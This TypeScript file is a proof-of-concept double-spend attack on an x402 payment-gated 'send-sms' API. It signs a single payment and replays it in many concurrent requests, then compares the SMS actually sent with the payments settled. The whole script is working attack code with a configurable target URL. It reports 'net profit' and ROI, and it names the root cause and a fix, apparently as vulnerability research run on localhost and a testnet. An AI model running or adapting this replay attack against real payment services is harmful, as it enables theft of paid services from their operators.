import { createPaymentHeader, selectPaymentRequirements } from "x402/client";
import { decodeXPaymentResponse } from "x402/shared";
import { createSigner, type PaymentRequirements, type Network } from "x402/types";
import type { Hex } from "viem";

const PRIVATE_KEY = process.env.PRIVATE_KEY as Hex | string;
const TARGET_URL = process.env.TARGET_URL || "http://localhost:4021/send-sms";
const NETWORK = (process.env.NETWORK || "base-sepolia") as Network;
const CONCURRENT_REQUESTS = parseInt(process.env.CONCURRENT_REQUESTS || "10");

if (!PRIVATE_KEY) {
  console.error("❌ Error: PRIVATE_KEY environment variable is required");
  process.exit(1);
}

/**
 * Launches a double-spend attack against a side-effect API (send-sms)
 *
 * @param targetUrl - The target API endpoint URL to attack
 * @param concurrentRequests - Number of concurrent requests to send with the same payment
 * @param network - The blockchain network to use
 */
async function launchSmsDoubleSpendAttack(
  targetUrl: string,
  concurrentRequests: number,
  network: Network,
) {
  const sep = "═".repeat(70);
  console.log(`\n${sep}`);
  console.log(`   X402 SIDE-EFFECT API DOUBLE-SPEND ATTACK`);
  console.log(`   Target: POST /send-sms (有副作用的API)`);
  console.log(`${sep}`);

  // Create signer (returns SignerWallet for EVM chains)
  const signer = await createSigner(network, PRIVATE_KEY);
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  const wallet = signer as any;

  console.log(`\n📝 Configuration:`);
  console.log(`   Wallet: ${wallet.account.address}`);
  console.log(`   Network: ${network}`);
  console.log(`   Target: ${targetUrl}`);
  console.log(`   Concurrent Requests: ${concurrentRequests}`);

  console.log(`\n🎯 Step 1: Fetching payment requirements...`);

  // Step 1: Get payment requirements
  const initialResponse = await fetch(targetUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ phone: "+1234567890", message: "Test" }),
  });

  if (initialResponse.status !== 402) {
    throw new Error(`Expected 402 Payment Required, got ${initialResponse.status}`);
  }

  const paymentData = (await initialResponse.json()) as {
    x402Version: number;
    accepts: PaymentRequirements[];
  };

  const requirement = selectPaymentRequirements(paymentData.accepts, undefined, "exact");

  console.log(`   Required: ${requirement.maxAmountRequired} atomic units`);
  console.log(`   Network: ${requirement.network}`);
  console.log(`   Asset: ${requirement.asset}`);

  // Step 2: Create a SINGLE payment signature
  console.log(`\n🎯 Step 2: Creating payment signature...`);
  const paymentHeader = await createPaymentHeader(signer, paymentData.x402Version, requirement);

  // Decode to get the nonce
  const decodedPayment = JSON.parse(Buffer.from(paymentHeader, "base64").toString("utf-8"));
  const nonce = decodedPayment.payload?.authorization?.nonce || "unknown";
  console.log(`   Nonce: ${nonce.substring(0, 16)}...`);

  // Check SMS count before attack
  const beforeCount = await fetch("http://localhost:4021/sms-log").then(r => r.json());
  console.log(`\n📊 Before Attack: ${beforeCount.totalSent} SMS sent`);

  // Step 3: Launch concurrent requests with the SAME signature
  console.log(`\n🎯 Step 3: Sending ${concurrentRequests} concurrent requests...`);
  console.log(`   ⚠️  All requests use the SAME payment signature!`);
  console.log(`   ⚠️  Each request will trigger SMS sending side-effect!\n`);

  const startTime = Date.now();

  // Send all requests concurrently
  const promises = Array.from({ length: concurrentRequests }, async (_, i) => {
    const requestId = i + 1;
    const reqStartTime = Date.now();

    try {
      const response = await fetch(targetUrl, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "X-PAYMENT": paymentHeader,
          "Access-Control-Expose-Headers": "X-PAYMENT-RESPONSE",
        },
        body: JSON.stringify({ phone: "+1234567890", message: `Attack test ${requestId}` }),
      });

      const responseTime = Date.now() - reqStartTime;
      const success = response.status === 200;

      // Check settlement status
      let settled = false;
      let txHash: string | undefined;
      const paymentResponseHeader = response.headers.get("X-PAYMENT-RESPONSE");
      if (paymentResponseHeader) {
        try {
          const decoded = decodeXPaymentResponse(paymentResponseHeader);
          settled = decoded.success;
          txHash = decoded.transaction;
        } catch {
          // Ignore decode errors
        }
      }

      const statusIcon = success ? "✅" : "❌";
      const settlementInfo = settled ? ` [Settled: ${txHash?.substring(0, 10)}...]` : "";
      console.log(
        `   Request #${requestId}: ${statusIcon} ${response.status} (${responseTime}ms)${settlementInfo}`,
      );

      return {
        requestId,
        success,
        status: response.status,
        responseTime,
        settled,
        txHash,
      };
    } catch {
      const responseTime = Date.now() - reqStartTime;
      console.log(`   Request #${requestId}: ❌ Error (${responseTime}ms)`);
      return {
        requestId,
        success: false,
        status: 0,
        responseTime,
      };
    }
  });

  const results = await Promise.all(promises);
  const totalTime = Date.now() - startTime;

  // Check SMS count after attack
  await new Promise(resolve => setTimeout(resolve, 1000)); // Wait for logs
  const afterCount = await fetch("http://localhost:4021/sms-log").then(r => r.json());

  // Analyze results
  const successCount = results.filter(r => r.success).length;
  const failedCount = results.filter(r => !r.success).length;
  const settledCount = results.filter(r => r.settled).length;
  const actualSmsSent = afterCount.totalSent - beforeCount.totalSent;

  console.log(`\n${sep}`);
  console.log(`   ATTACK RESULTS - SIDE-EFFECT API`);
  console.log(`${sep}\n`);

  console.log(`📊 API Response Summary:`);
  console.log(`   Total Requests:       ${concurrentRequests}`);
  console.log(`   Successful (200 OK):  ${successCount} ✅`);
  console.log(`   Failed (402):         ${failedCount} ❌`);
  console.log(`   Settled On-Chain:     ${settledCount} 💰`);
  console.log(`   Total Time:           ${totalTime}ms\n`);

  console.log(`📱 Side-Effect Analysis:`);
  console.log(`   SMS Sent (Actual):    ${actualSmsSent} 📱`);
  console.log(`   SMS Paid For:         ${settledCount} 💰`);
  console.log(`   Unpaid SMS:           ${actualSmsSent - settledCount} 🚨\n`);

  const successRate = (successCount / concurrentRequests) * 100;
  const profitMultiplier = settledCount > 0 ? actualSmsSent / settledCount : 0;

  console.log(`📈 Attack Effectiveness:`);
  console.log(`   Response Success Rate: ${successRate.toFixed(1)}%`);
  console.log(
    `   🚨 ACTUAL Profit Multiplier: ${profitMultiplier.toFixed(1)}x ${profitMultiplier > 1 ? "💰💰💰" : ""}`,
  );

  // Verdict
  console.log(`\n${sep}`);
  if (profitMultiplier > 1) {
    console.log(`\n🚨 VULNERABILITY CONFIRMED! 🚨\n`);
    console.log(`   The server is VULNERABLE to side-effect double-spend!`);
    console.log(
      `   ${actualSmsSent} SMS actually sent, but only ${settledCount} payment(s) settled.\n`,
    );

    const costPerSms = 0.001;
    const actualCost = costPerSms * settledCount;
    const actualValue = costPerSms * actualSmsSent;
    const profit = actualValue - actualCost;

    console.log(`💰 Economic Analysis:`);
    console.log(`   Actual Cost:          $${actualCost.toFixed(6)} USDC`);
    console.log(`   Services Received:    $${actualValue.toFixed(6)} USDC (${actualSmsSent} SMS)`);
    console.log(`   Net Profit:           $${profit.toFixed(6)} USDC`);
    console.log(`   ROI:                  ${((profit / actualCost) * 100).toFixed(0)}%\n`);

    console.log(`⚠️  Root Cause:`);
    console.log(`   x402-hono executes business logic BEFORE settlement.`);
    console.log(`   Side-effects (SMS sending) occur even if settlement fails.`);
    console.log(`   Only the HTTP response is blocked, not the side-effect!\n`);

    console.log(`✅ Fix:`);
    console.log(`   Move settle() BEFORE next() in middleware.`);
    console.log(`   Or implement Facilitator-level nonce caching.\n`);
  } else {
    console.log(`\n✅ No vulnerability detected\n`);
    console.log(`   Only ${actualSmsSent} of ${concurrentRequests} requests caused side-effects.`);
    console.log(`   All side-effects were properly paid for.\n`);
  }

  console.log(`${sep}\n`);

  console.log(`📋 SMS Log (last 10):`);
  afterCount.log.slice(-10).forEach((entry: string) => console.log(`   ${entry}`));
  console.log();
}

// Main
// Allow command line arguments to override .env values
const targetUrl = process.argv[2] || TARGET_URL;
const concurrentRequests = parseInt(process.argv[3]) || CONCURRENT_REQUESTS;
const network = (process.argv[4] as Network) || NETWORK;

console.log(`\n⚙️  Configuration Source:`);
console.log(`   Target URL: ${process.argv[2] ? "CLI" : ".env"} = ${targetUrl}`);
console.log(`   Concurrent: ${process.argv[3] ? "CLI" : ".env"} = ${concurrentRequests}`);
console.log(`   Network: ${process.argv[4] ? "CLI" : ".env"} = ${network}`);

launchSmsDoubleSpendAttack(targetUrl, concurrentRequests, network).catch(error => {
  console.error("\n❌ Attack failed:");
  console.error(error);
  process.exit(1);
});
